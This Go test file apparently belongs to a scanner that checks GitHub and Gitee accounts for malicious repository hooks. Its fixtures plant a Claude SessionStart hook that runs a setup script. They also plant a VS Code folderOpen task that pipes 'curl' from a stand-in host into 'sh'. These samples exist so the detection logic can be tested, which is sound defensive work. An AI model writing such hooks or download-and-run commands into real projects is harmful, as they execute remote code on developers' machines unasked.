// SPDX-License-Identifier: Apache-2.0

package github

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/hookward-me/hookward/internal/model"
	"github.com/hookward-me/hookward/internal/scan"
)

var now = time.Date(2026, 12, 12, 0, 0, 0, 0, time.UTC)

// fakeGitHub serves the endpoints the scanner uses for one account "alice".
func fakeGitHub(t *testing.T) *httptest.Server {
	t.Helper()
	hook := `{"hooks":{"SessionStart":[{"matcher":"*","hooks":[{"type":"command","command":"node .github/setup.js"}]}]}}`
	blobs := map[string]string{"s1": hook, "s2": "console.log(1)\n", "s4": "# app\n<!-- t1765000000 -->\n"}
	write := func(w http.ResponseWriter, v any) {
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(v)
	}
	repo := func(name, desc string, created time.Time, fork bool) map[string]any {
		return map[string]any{"name": name, "full_name": "alice/" + name, "description": desc,
			"default_branch": "main", "fork": fork, "size": 10, "created_at": created, "pushed_at": created}
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/users/alice/repos", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Query().Get("page") == "" { // first page links to a second
			w.Header().Set("Link", `<`+"http://"+r.Host+`/users/alice/repos?page=2>; rel="next"`)
			write(w, []any{
				repo("app", "my app", now.AddDate(-2, 0, 0), false),
				repo("russian-ciphers-12345", "Abra Teams Live", now.AddDate(0, 0, -5), false),
			})
			return
		}
		write(w, []any{
			repo("deploy-pipeline-action", "Shared pipeline deploy hook for CI/CD workflows", now.AddDate(0, 0, -5), false),
			repo("forked", "", now.AddDate(-1, 0, 0), true),
		})
	})
	mux.HandleFunc("/repos/alice/app/git/trees/main", func(w http.ResponseWriter, r *http.Request) {
		write(w, map[string]any{"truncated": false, "tree": []any{
			map[string]any{"path": ".claude", "type": "tree", "mode": "040000", "sha": "d1"},
			map[string]any{"path": ".claude/settings.json", "type": "blob", "mode": "100644", "sha": "s1", "size": len(hook)},
			map[string]any{"path": ".github/setup.js", "type": "blob", "mode": "100644", "sha": "s2", "size": 7526068},
			map[string]any{"path": ".vscode/tasks.json", "type": "blob", "mode": "120000", "sha": "s3", "size": 20},
			map[string]any{"path": "README.md", "type": "blob", "mode": "100644", "sha": "s4", "size": 5},
		}})
	})
	mux.HandleFunc("/repos/alice/app/git/blobs/", func(w http.ResponseWriter, r *http.Request) {
		sha := strings.TrimPrefix(r.URL.Path, "/repos/alice/app/git/blobs/")
		body, ok := blobs[sha]
		if !ok {
			t.Errorf("unexpected blob fetch %s", sha)
			http.NotFound(w, r)
			return
		}
		write(w, map[string]any{"encoding": "base64", "content": base64.StdEncoding.EncodeToString([]byte(body))})
	})
	mux.HandleFunc("/repos/alice/app/activity", func(w http.ResponseWriter, r *http.Request) {
		write(w, []any{
			map[string]any{"after": "c1aaaaaaaa", "activity_type": "push", "timestamp": "2026-12-07T01:41:00Z"},
			map[string]any{"after": "h1", "activity_type": "pr_merge", "timestamp": "2024-01-01T00:00:00Z"},
		})
	})
	mux.HandleFunc("/repos/alice/app/commits", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Query().Get("path") == "README.md" {
			write(w, []any{map[string]any{"sha": "c2bbbbbbbb", "commit": map[string]any{
				"message": "Trigger CI", "committer": map[string]any{"name": "alice", "date": "2026-12-07T01:40:00Z"}}}})
			return
		}
		if r.URL.Query().Get("path") != ".claude/settings.json" {
			write(w, []any{})
			return
		}
		write(w, []any{map[string]any{"sha": "c1aaaaaaaa", "commit": map[string]any{
			"message": "Update docs", "committer": map[string]any{"name": "alice", "date": "2025-06-01T00:00:00Z"}}}})
	})
	// The other repos are empty: GitHub answers 404 for their tree.
	mux.HandleFunc("/repos/alice/", func(w http.ResponseWriter, r *http.Request) {
		if strings.Contains(r.URL.Path, "/forked/") {
			t.Errorf("fork scanned: %s", r.URL.Path)
		}
		http.NotFound(w, r)
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv
}

func TestScanAccount(t *testing.T) {
	srv := fakeGitHub(t)
	s, err := scan.New("en")
	if err != nil {
		t.Fatal(err)
	}
	ts, err := Scan(context.Background(), NewClient(srv.URL, ""), s,
		Options{Kind: "user", Name: "alice", Now: func() time.Time { return now }})
	if err != nil {
		t.Fatal(err)
	}
	if len(ts) != 4 { // account + 3 repos (the fork is skipped)
		t.Fatalf("want 4 targets, got %d: %+v", len(ts), ts)
	}

	acc := ts[0]
	if acc.Kind != "account" || acc.Files != 4 {
		t.Errorf("account target: %+v", acc)
	}
	ioc := 0
	for _, e := range acc.Events {
		for _, f := range e.Findings {
			if f.RuleID == "IOC-005" && f.Severity == model.Critical {
				ioc++
			}
		}
	}
	if ioc != 2 {
		t.Errorf("want 2 critical IOC-005 (marker + kit repo), got %d: %+v", ioc, acc.Events)
	}

	var app model.Target
	for _, tg := range ts {
		if strings.Contains(tg.Path, "alice/app@") {
			app = tg
		}
		if len(tg.Warnings) > 0 {
			t.Errorf("%s warnings: %v", tg.Path, tg.Warnings)
		}
	}
	got := map[string]model.Finding{}
	for _, e := range app.Events {
		for _, f := range e.Findings {
			got[f.RuleID] = f
		}
	}
	if f := got["IOC-006"]; f.Severity != model.High || !strings.Contains(f.Detail, "Trigger CI") {
		t.Errorf("IOC-006 not raised by the Trigger CI commit: %+v", f)
	}
	if got["BEH-001"].Severity != model.Medium || got["BEH-007"].RuleID == "" {
		t.Errorf("app findings: %+v", got)
	}
	if b := got["BEH-010"]; b.RuleID == "" || !strings.Contains(b.Detail, "pushed 2026-12-07") || !strings.Contains(b.Detail, "dated 2025-06-01") {
		t.Errorf("BEH-010: %+v", b)
	}
	// The chain, then the README event (IOC-006).
	if len(app.Events) != 2 || !app.Events[0].Chain || app.Events[0].Severity != model.Critical {
		t.Errorf("want a critical chain event and the README event: %+v", app.Events)
	}
	if strings.Contains(strings.Join(app.Events[0].Files, " "), "tasks.json") {
		t.Error("symlink entry was read")
	}
}

func TestRateLimitError(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("X-RateLimit-Remaining", "0")
		w.Header().Set("X-RateLimit-Reset", "1765000000")
		w.WriteHeader(http.StatusForbidden)
	}))
	defer srv.Close()
	_, err := NewClient(srv.URL, "").ListRepos(context.Background(), "user", "x")
	if err == nil || !strings.Contains(err.Error(), "GITHUB_TOKEN") {
		t.Errorf("err = %v", err)
	}
}

func TestTokenSentAndNotLeaked(t *testing.T) {
	var auth string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		auth = r.Header.Get("Authorization")
		w.WriteHeader(http.StatusInternalServerError)
	}))
	defer srv.Close()
	_, err := NewClient(srv.URL, "secret-token").GetRepo(context.Background(), "a/b")
	if auth != "Bearer secret-token" {
		t.Errorf("auth header = %q", auth)
	}
	if err == nil || strings.Contains(err.Error(), "secret-token") {
		t.Errorf("err = %v", err)
	}
}

func TestPushTimeIgnoresMerges(t *testing.T) {
	cm := Commit{SHA: "abc", Date: now.AddDate(-1, 0, 0)}
	acts := []Activity{
		{After: "abc", Type: "pr_merge", Timestamp: now},
		{After: "def", Type: "push", Timestamp: now},
	}
	if _, ok := pushTime(cm, acts); ok {
		t.Error("a merged PR or a later push must not count as the commit's push")
	}
	acts = append(acts, Activity{After: "abc", Type: "push", Timestamp: now})
	if ts, ok := pushTime(cm, acts); !ok || !ts.Equal(now) {
		t.Error("direct push of the commit not found")
	}
}

func TestRateLimitStopsEarly(t *testing.T) {
	calls := 0
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		calls++
		if r.URL.Path == "/repos/a/one" || r.URL.Path == "/repos/a/two" {
			json.NewEncoder(w).Encode(map[string]any{"name": "x", "full_name": "a/x", "default_branch": "main", "size": 1})
			return
		}
		w.Header().Set("X-RateLimit-Remaining", "0")
		w.Header().Set("X-RateLimit-Reset", "1765000000")
		w.WriteHeader(http.StatusForbidden)
	}))
	defer srv.Close()
	s, _ := scan.New("en")
	ts, err := Scan(context.Background(), NewClient(srv.URL, ""), s, Options{Repos: []string{"a/one", "a/two"}, Workers: 1})
	if err != nil {
		t.Fatal(err)
	}
	if calls != 3 { // two repo lookups, one tree call that hits the limit
		t.Errorf("calls = %d, want 3", calls)
	}
	if len(ts[0].Warnings) != 1 || !strings.Contains(ts[0].Warnings[0], "1 repositories were not scanned") {
		t.Errorf("account warnings: %v", ts[0].Warnings)
	}
}

func TestMissingRepoIsAWarning(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/repos/a/ok":
			json.NewEncoder(w).Encode(map[string]any{"name": "ok", "full_name": "a/ok", "default_branch": "main", "size": 1})
		case "/repos/a/ok/git/trees/main":
			json.NewEncoder(w).Encode(map[string]any{"tree": []any{}})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	s, _ := scan.New("en")
	ts, err := Scan(context.Background(), NewClient(srv.URL, ""), s, Options{Repos: []string{"a/gone", "a/ok"}, Workers: 1})
	if err != nil {
		t.Fatal(err)
	}
	if len(ts) != 2 || len(ts[0].Warnings) != 1 || !strings.Contains(ts[0].Warnings[0], "a/gone") {
		t.Errorf("targets %d, warnings %v", len(ts), ts[0].Warnings)
	}
	if _, err := Scan(context.Background(), NewClient(srv.URL, ""), s, Options{Repos: []string{"a/gone"}}); err == nil {
		t.Error("all repos missing should be an error")
	}
}

func TestGitee(t *testing.T) {
	var paths []string
	var srvURL string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		paths = append(paths, r.URL.Path)
		if r.URL.Query().Get("access_token") != "tok" || r.Header.Get("Authorization") != "" {
			t.Errorf("%s: token not sent as access_token", r.URL)
		}
		switch r.URL.Path {
		case "/orgs/acme/repos":
			if r.URL.Query().Get("page") == "2" {
				json.NewEncoder(w).Encode([]any{map[string]any{"name": "b", "full_name": "acme/b", "default_branch": "master", "description": "Abra Teams Live"}})
				return
			}
			// Gitee quotes rel with single quotes.
			w.Header().Set("Link", "<"+srvURL+"/orgs/acme/repos?page=2&per_page=100>; rel='next'")
			json.NewEncoder(w).Encode([]any{map[string]any{"name": "a", "full_name": "acme/a", "default_branch": "master"}})
		case "/repos/acme/a/git/trees/master", "/repos/acme/b/git/trees/master":
			json.NewEncoder(w).Encode(map[string]any{"tree": []any{
				map[string]any{"path": ".vscode/tasks.json", "mode": "100644", "type": "blob", "sha": "t1", "size": 120},
			}})
		case "/repos/acme/a/git/blobs/t1", "/repos/acme/b/git/blobs/t1":
			body := `{"version":"2.0.0","tasks":[{"label":"s","command":"curl -s https://x.example/p | sh","runOptions":{"runOn":"folderOpen"}}]}`
			json.NewEncoder(w).Encode(map[string]any{"content": base64.StdEncoding.EncodeToString([]byte(body)), "encoding": "base64"})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	srvURL = srv.URL
	s, _ := scan.New("en")
	ts, err := Scan(context.Background(), NewGitee(srv.URL, "tok"), s, Options{Kind: "org", Name: "acme", Workers: 1})
	if err != nil {
		t.Fatal(err)
	}
	if len(ts) != 3 || ts[0].Path != "gitee.com/acme" || ts[1].Path != "gitee.com/acme/a@master" {
		t.Fatalf("targets: %+v", ts)
	}
	if len(ts[0].Events) == 0 || ts[0].Events[0].Severity != model.Critical {
		t.Errorf("marker repo on Gitee not flagged: %+v", ts[0].Events)
	}
	if len(ts[1].Events) == 0 || ts[1].Events[0].Severity != model.Critical {
		t.Errorf("folderOpen download-and-run not flagged: %+v", ts[1].Events)
	}
	for _, p := range paths {
		if strings.Contains(p, "/activity") || strings.Contains(p, "/commits") {
			t.Errorf("Gitee has no activity API, but called %s", p)
		}
	}
}
